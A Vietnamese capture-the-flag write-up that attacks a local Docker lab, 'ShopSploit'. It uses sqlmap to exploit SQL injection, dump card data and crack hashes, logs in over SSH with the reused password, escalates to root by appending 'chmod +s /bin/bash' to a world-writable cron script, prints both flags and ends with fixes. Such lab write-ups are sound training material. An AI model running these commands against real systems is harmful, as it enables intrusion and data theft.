# Writeup – ShopSploit

Con máy này là một web bán đồ công nghệ tên ShopSploit, viết bằng Flask
và chạy trong Docker. Mục tiêu là khai thác để lấy được hai flag (một
của user, một của root). Dưới đây là các bước mình đã làm.

## 1. Dựng máy mục tiêu

Đầu tiên mình bật app lên bằng docker:

```bash
cd Desktop/CTF/DEMO/shopsploit/shopsploit
docker compose up
```

App chạy ở http://127.0.0.1:5000. Nhìn log thấy nó nhận request kiểu GET
/?q=hehe nên khả năng cao tham số q này được đẩy thẳng vào câu truy vấn
database.

![shopsploit-app-running](images/shopsploit-app-running.jpg)

*Hình 1. App ShopSploit chạy ở cổng 5000*

## 2. SQL Injection bằng sqlmap

Trang chủ có ô tìm kiếm "Find your next gadget", dữ liệu gửi qua tham số
q. Mình thử quăng sqlmap vào luôn:

```bash
sqlmap -u "http://127.0.0.1:5000/?q=hehe" --batch
```

(--batch để nó tự trả lời các câu hỏi, khỏi phải ngồi gõ y/n). sqlmap
báo tham số q dính lỗi UNION injection, database là SQLite, và có 3
bảng: customers, products, users.

![shopsploit-sqlmap-union-tables](images/shopsploit-sqlmap-union-tables.jpg)

*Hình 2. sqlmap phát hiện injection và liệt kê các bảng*

Dump thử bảng customers xem có gì:

```bash
sqlmap -u "http://127.0.0.1:5000/?q=hehe" --batch -T customers --dump
```

(-T chọn tên bảng, --dump để lấy hết dữ liệu trong bảng ra). Kết quả lòi
ra cả số thẻ tín dụng của khách, nhìn hơi ghê.

![shopsploit-customers-dump](images/shopsploit-customers-dump.jpg)

*Hình 3. Bảng customers bị dump, lộ cả số thẻ*

Tiếp tục dump bảng users:

```bash
sqlmap -u "http://127.0.0.1:5000/?q=hehe" --batch -T users --dump
```

Lần này cột password toàn là hash nên sqlmap hỏi có crack không, mình
chọn Y và để nó dùng từ điển mặc định. Ngồi chờ một lúc thì nó crack
được tài khoản **mcarter** ra mật khẩu **butterfly**. Hai hash còn lại
thì admin xài bcrypt nên chịu, còn support xài md5 nhưng không có trong
từ điển.

![shopsploit-sqlmap-crack-md5](images/shopsploit-sqlmap-crack-md5.jpg)

*Hình 4. sqlmap crack hash md5 bằng từ điển*

![shopsploit-users-dump-cracked](images/shopsploit-users-dump-cracked.jpg)

*Hình 5. Bảng users, mcarter ra mật khẩu butterfly*

## 3. Thử lại hash trên CrackStation

Để chắc, mấy hash md5 mình copy lên trang crackstation.net tra thử
(trang này tra bảng dựng sẵn, ăn md5 rất nhanh nhưng bó tay với bcrypt).

![shopsploit-crackstation](images/shopsploit-crackstation.jpg)

*Hình 6. CrackStation – tra hash online*

## 4. Quét cổng bằng nmap

Có user/pass rồi thì phải tìm đường vào máy. Mình quét nmap:

```bash
nmap -sV -sC 127.0.0.1
```

(-sV để xem version của dịch vụ đang chạy, -sC chạy mấy script mặc định
của nmap). Thấy máy mở telnet (23), ssh và http. Điểm đáng chú ý là
**ssh không nằm ở cổng 22 mà ở cổng 2222**.

![shopsploit-nmap-scan](images/shopsploit-nmap-scan.jpg)

*Hình 7. Kết quả nmap, ssh nằm ở cổng 2222*

## 5. SSH vào máy

Thử ssh bằng mcarter / butterfly. Lúc đầu mình gõ ssh mcarter@127.0.0.1
-p 2222 (gõ thiếu "p") nên nó báo refused ở cổng 22, sửa lại thành -p 2222
là vào được:

```bash
ssh mcarter@127.0.0.1 -p 2222
```

Nhập mật khẩu butterfly là vào được shell với user mcarter.

![shopsploit-ssh-login](images/shopsploit-ssh-login.jpg)

*Hình 8. Đăng nhập ssh thành công*

## 6. Lấy user flag

Vào được rồi thì xem mình là ai và trong thư mục có gì:

```bash
whoami
id
ls -la
cat user.txt
```

File user.txt chính là flag đầu tiên.

![shopsploit-user-flag](images/shopsploit-user-flag.jpg)

*Hình 9. user flag trong user.txt*

User flag: **FIA{ssh_f00th0ld_p4ssw0rd_r3us3}**

## 7. Leo quyền lên root

mcarter chỉ là user thường, không có sudo. Hướng mình chọn là đi tìm
file nào mà mọi user đều ghi được nhưng lại do root chạy.

Đoạn này mình gõ sai cú pháp find mấy lần (find dùng -perm / -type một
gạch chứ không phải hai gạch, và phải 2>/dev/null chứ không phải
2>dev/null), nên mở find --help ra coi lại:

![shopsploit-find-help](images/shopsploit-find-help.jpg)

*Hình 10. Mở find --help xem lại cú pháp*

Sau đó chạy đúng để tìm file ghi được bởi mọi người:

```bash
find / -perm -o+w -type f 2>/dev/null
```

(-perm -o+w lọc file có quyền ghi cho "others", -type f chỉ lấy file
thường, 2>/dev/null để bỏ bớt mấy dòng Permission denied). Trong đống
kết quả có /opt/backup/backup.sh ghi được cho mọi user. File backup kiểu
này thường được root chạy định kỳ qua cron.

![shopsploit-writable-backup-script](images/shopsploit-writable-backup-script.jpg)

*Hình 11. Tìm thấy /opt/backup/backup.sh ghi được*

Vậy nên mình chèn thêm một dòng vào cuối script đó, cho nó set SUID cho
/bin/bash:

```bash
echo "chmod +s /bin/bash" >> /opt/backup/backup.sh
```

Chờ một lúc cho cron của root chạy script, rồi chạy bash với -p (để
không bị hạ quyền). Lúc này /bin/bash đã có SUID của root nên mình được
luôn shell root:

```bash
/bin/bash -p
whoami
root
```

## 8. Lấy root flag

Có quyền root rồi thì đọc flag trong thư mục /root:

```bash
cd /root
cat root.txt
```

![shopsploit-root-flag](images/shopsploit-root-flag.jpg)

*Hình 12. Shell root và root flag*

Root flag: **FIA{w3_@r3_th3_b3s1_w3b_3xpl01tat10n}**

## Nhận xét

Nhìn lại thì con máy dính mấy lỗi khá cơ bản: ô tìm kiếm cho dữ liệu đi
thẳng vào câu SQL nên bị injection, mật khẩu trong database băm bằng md5
yếu lại còn trùng với mật khẩu ssh, và cái script backup để quyền ghi
cho cả user thường trong khi root lại chạy nó, nên leo lên root khá dễ.
Nếu sửa thì nên dùng truy vấn tham số hóa cho phần tìm kiếm, băm mật
khẩu bằng bcrypt, và chỉnh lại quyền file cho mấy script của root.
